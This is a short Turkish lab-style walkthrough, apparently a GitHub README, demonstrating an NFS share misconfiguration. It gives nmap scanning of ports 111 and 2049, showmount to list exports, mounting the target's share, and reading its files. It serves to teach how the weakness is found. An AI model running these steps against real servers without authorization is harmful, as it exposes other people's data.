
Temel Linux ve ağ dosya paylaşımı zafiyetini gösteren senaryo:

Misconfiguration-Yanlış Yapılandırma (Sadece şu IP adresleri veya şifreyi biliyorsa bağlansın'ın devre dışı bırakılması)


1) Hedefi tarayıp NFS servisini tespit et: <br>
nmap -p 111,2049 <Hedef_Ip>   <br>
Portların karşısında open yazan varsa NFS servisi çalışıyor demektir.<br>
111- Danışma portu <br>
2049- Danışmadan aldığımız oda numarasıyla gidiyoruz.  <br>

2)Sunucunun dışarıya açtığı paylaşımları listele: <br>
showmount -e <Hedef_Ip>  <br>

3)Paylaşılan dizinin yerel makineye bağlanması:<br>
mkdir /tmp/aktarim  <br>
  Ardından uzaktaki klasörü kendi klasörüne bağla:  <br>
sudo mount -t nfs <Hedef_Ip>:/paylasilan_dizin /tmp/aktarim <br>

4) Bağladığın dizindeki dosyaları incele, bilgileri bul: <br>
   Klasöre git: <br>
cd /tmp/aktarim <br>
   Dosyaları listele: <br>
ls -la <br>
   İçindeki metni oku: <br>
cat dosya_adi.txt <br> 
   <img width="1112" height="715" alt="Ekran görüntüsü 2026-12-06 184055" src="https://github.com/user-attachments/assets/ab1b5f58-a358-4f76-a34b-c9f24a1b990f" />
   <img width="837" height="572" alt="Ekran görüntüsü 2026-12-06 184630" src="https://github.com/user-attachments/assets/55f8b72b-d966-4ec2-ab8e-25ace448b29f" />


   !! Başında "." bulunan dosyalar sistem dosyalarıdır.
